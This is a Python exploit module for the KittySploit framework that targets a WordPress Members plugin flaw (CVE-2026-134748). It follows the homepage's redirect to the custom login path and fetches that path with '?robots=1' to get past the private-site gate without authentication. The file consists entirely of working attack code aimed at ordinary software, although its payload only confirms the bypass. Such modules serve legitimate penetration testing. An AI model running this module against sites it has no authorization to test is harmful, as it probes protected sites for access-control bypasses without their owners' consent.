#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-134748 — Members private site bypass via loginpath robots override."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Members CVE-2026-134748 private site bypass",
        "description": (
            "Follows redirect to custom login path and fetches robots=1 to "
            "exempt login URL from private-site gate."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-134748"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-134748"],
        "tags": ["wordpress", "members", "cve-2026-134748", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": ["scanner/http/wp_members_cve_2026_134748_detect"],
            },
        },
    }

    def run(self):
        home = self.http_request("GET", "/", allow_redirects=False)
        if not home or int(home.status_code or 0) != 302:
            print_error("Expected 302 from homepage")
            return False
        loc = str(home.headers.get("Location", ""))
        m = re.search(r"https?://[^/]+(/[^?\s]*)", loc)
        if not m:
            print_error("Could not parse login redirect path")
            return False
        loginpath = m.group(1)
        r = self.http_request("GET", f"{loginpath}?robots=1", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("robots=1 bypass fetch failed")
            return False
        body = r.text or ""
        if "User-agent: *" not in body or "Disallow: /wp-admin/" not in body:
            print_error("robots.txt content not returned on login path")
            return False
        print_success(f"Login path {loginpath} served robots.txt without auth")
        self.set_info(severity="medium", cve="CVE-2026-134748", login_path=loginpath)
        return True